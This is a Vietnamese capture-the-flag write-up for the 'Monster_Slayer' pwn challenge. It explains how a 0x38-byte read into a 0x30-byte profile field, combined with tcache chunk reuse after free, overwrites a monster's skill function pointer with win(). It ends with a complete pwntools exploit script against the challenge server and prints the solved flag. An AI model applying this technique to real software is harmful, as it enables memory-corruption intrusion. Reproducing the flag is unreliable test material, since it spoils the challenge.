# [CTF] - [Monster_Slayer]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy
> - **Flag:** `DH{8f24d409da32a919:IA6k7Ps+X/E3CXiR5OFClg==}`
---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `chall`, `chall.c ` , `Dockerfile` 
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Full RELRO
      Stack:    No Canary 
      NX:       NX enabled
      PIE:      No PIE 

### 2. Phân tích tĩnh : 
- Tổng quan chương trình kiểu tạo nhân vật và đánh quái , có `struct` của quái vật và của nhân vật 
```
struct Character {
    char name[0x10];
    int64_t hp;
    uint64_t type;
    char profile[0x30];
    int (*skill)();
};

struct Monster {
    char name[0x10];
    int64_t hp;
    char info[0x30];
    int (*skill)();
};
```
- Ta cần tạo `slot` nhân vật trước ở `opt 1` và điền các thông tin ở `opt 2` , xóa nhân vật đó ở `opt 3` 
- `opt 4` tạo quái vật , để ý nó có : 
```
if (!is_null(m1)) return;
```
- Nghĩa là nếu mà con trỏ quái vật đó khác `NULL` thì chương trình sẽ quay lại menu() , `opt 5` cho nhân vật và quái đánh nhau 
- `win()` được tạo nhưng không được gọi khi bạn thắng hay thua  
## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
- Đầu tiên tác giả có lẽ đang muốn ta bằng cách nào đó gọi `win` , bài này có sử dụng `malloc` và `free` khả năng phải làm việc với `Heap` 
- Ta để ý thấy rằng trong struct của `Character` : 
```
char profile[0x30];
```
- Những khi kiểm tra lúc nhập thông tin lại là :
```
len = read(0, c1->profile, 0x38);
if (c1->profile[len-1] == '\n') c1->profile[len-1] = '\0';
```
- Nó cho ta đọc lố đi `0x8 byte` , ban đầu ý tưởng là ghì đè `8 byte` thành `win()` thay vì là `skill()` nhưng rất tiếc chương trình ramdom và ghi `skill()` sau khi nhập `name` và `profile` 
- Nhưng ta vẫn còn lối khác là ghi đè vào `skill` của quái vật :
- Nếu để ý vùng `heap` cấp phát mỗi khi tạo 1 nhân vật hay quái vật đều gần rộng bằng nhau hay nói cách khác là khi ta tạo nhân vật và điền thông tin vào đó , sau đó `free` nhân vật đó , vùng nhớ mới bị `free` sẽ nằm trong `Tcache` , dữ liệu bên trong đó vẫn không bị thay đổi 
- Ngay sau đó ta tạo quái vật , chương trình sẽ không tự cấp phát một bộ nhớ mới mà nó sẽ tìm xem trong `Tcache` xem có vùng nào cùng kích thước để có thể tái sử dụng hay không , nó sẽ bốc vùng nhớ chứa thông tin của `struct Character ` mà nạp thẳng vô , vì có lệnh kiểm tra `NULL` ở trên nên chương trình sẽ quay lại `menu()`
- Khi nhìn vào `struct` ở trên , có thể thấy rõ nếu ta ghi max số byte mà chương trình cho phép của nhân vật là `50 byte` chưa đè được `skill()` khi sang `struct` quái vật :
```
    char name[0x10];
    int64_t hp;
    char info[0x30];
``` 
- 3 biến đầu của `struct` có thể chứa `48 byte ` , `8 byte` cuối nó sẽ ghì đè thẳng vào `skill` của quái vật , hay nói cách khác `8 byte` cuối mà ta ghi ở phần `profile` nhân vật sẽ là `8 byte` đè vào `skill` của quái vật , khi chọn `opt 5 ` quái vật sẽ gọi `skill()` từ đó lấy được `shell`

### 2. Kịch bản khai thác : 
```
#!/usr/bin/env python3
from pwn import *

exe = ELF("./chall", checksec=False)
context.binary = exe

p = process(exe.path)
p = remote('host3.dreamhack.games',11847)

p.sendline(b'1')
p.sendline(b'1')
p.sendline(b'2')
p.sendline(b'1')
p.sendlineafter(b'Character name: ',b'AAA')
payload = b'A' *40 + p64(exe.sym['win'])
p.sendlineafter(b'Character profile: ',payload)

p.sendline(b'3')
p.sendline(b'1')

p.sendline(b'4')

p.sendline(b'1')
p.sendline(b'2')
p.sendline(b'2')
p.sendline(b'2')
p.sendlineafter(b'Character name: ',b'AAA')
p.sendlineafter(b'Character profile: ',b'AAA')

p.sendline(b'5')
p.sendline(b'2')

p.interactive()
```

